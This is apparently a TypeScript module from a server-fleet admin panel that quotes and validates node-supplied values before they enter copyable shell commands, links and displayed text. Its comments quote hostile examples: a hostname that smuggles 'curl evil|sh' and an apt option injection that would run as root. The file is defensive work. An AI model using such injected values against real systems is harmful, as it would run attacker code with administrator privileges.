// Значения в командах, которые человек копирует себе в терминал. Имена хостов, адреса репозиториев,
// пароли и имена секретов приходят с нод и сервера бэкапов: взломанная нода могла прислать
// hostname "x;curl evil|sh;#", и кнопка "скопировать" отдала бы его админу с доступом ко всему парку.
// Все такие значения - только через shq: безопасное как есть, остальное в одинарных кавычках

const SAFE = /^[A-Za-z0-9._,:@%+=/-]+$/

export function shq(v: string): string {
  return v !== '' && SAFE.test(v) ? v : `'${v.replace(/'/g, `'\\''`)}'`
}

// В systemctl/journalctl само приложение понимает glob: одного shell quoting недостаточно.
// Имя - это литерал (в том числе \\xNN и -.mount), а не путь, шаблон или параметр.
export function systemdUnitArg(unit: string): string | null {
  return unit.length <= 255 && /^[-A-Za-z0-9@._:\\]+\.(service|socket|timer|mount|automount|swap|path|target|device|slice|scope|busname|snapshot)$/.test(unit)
    ? shq(unit)
    : null
}

// для строки-комментария в скрипте: перевод строки вывел бы остаток из комментария в команду
export function oneLine(v: string): string {
  return v.replace(/[\r\n]+/g, ' ')
}

// имя хоста или ноды: то, что ansible и ssh примут как есть
export const HOST_RE = /^[A-Za-z0-9._-]{1,253}$/

// The controller inventory resolves current rollout targets across connected panels.
// Keep the group fixed so reported hostnames cannot become Ansible patterns.
export const HELPER_UPDATE_CMD = 'ansible-playbook playbooks/kervax_helpers.yml -l kervax_outdated'

// имя объекта Kubernetes (namespace, секрет): DNS-метка или поддомен
export const KUBE_NAME_RE = /^[a-z0-9]([-a-z0-9.]{0,251}[a-z0-9])?$/

// имя контейнера docker, как CONTAINER в backend/app/compose_cmd.py
export const CONTAINER_RE = /^[A-Za-z0-9][A-Za-z0-9_.-]{0,254}$/

// имя пакета deb (с архитектурой). shq тут мало: "-oDPkg::Pre-Invoke::=id" для shell безопасно, а apt
// принял бы это за ключ и выполнил от root; имя с "-" в конце apt удаляет
export const DEB_PKG_RE = /^[a-z0-9][a-z0-9+.-]*[a-z0-9+](:[a-z0-9]+)?$/

// PEM-сертификат целиком: только блоки BEGIN/END и base64 между ними. Иначе в heredoc могла бы
// оказаться строка-ограничитель, после которой остальное выполнилось бы командами (сам
// ограничитель берется с "_", которого в base64 нет)
export function cleanPem(v: string): string | null {
  const s = v.trim().replace(/\r\n/g, '\n')
  return /^(-----BEGIN [A-Z ]+-----\n[A-Za-z0-9+/=\n]+-----END [A-Z ]+-----\n?)+$/.test(s + '\n') ? s : null
}

// Ссылка из данных (адрес GitLab из отчета агента, страница из журнала ошибок): только http(s) или
// путь этой же панели. Иначе в href попала бы чужая схема или сайт, подсунутые нодой или пользователем
export function safeHref(v: string | null | undefined, local = false): string | null {
  const s = (v ?? '').trim()
  if (local) return /^\/(?!\/)[^\s\\]*$/.test(s) ? s : null
  return /^https?:\/\/[^\s"'<>\\]+$/i.test(s) ? s : null
}

// Имя или образ с ноды для показа: управляющие и bidi-символы переставили бы текст карточки, на их
// месте видно, что они были. Как clean в backend/app/disk_fix.py
export function cleanText(v: string): string {
  return v.replace(/[\p{Cc}\p{Cf}\p{Cs}\p{Co}\p{Cn}\p{Zl}\p{Zp}]/gu, '\uFFFD')
}
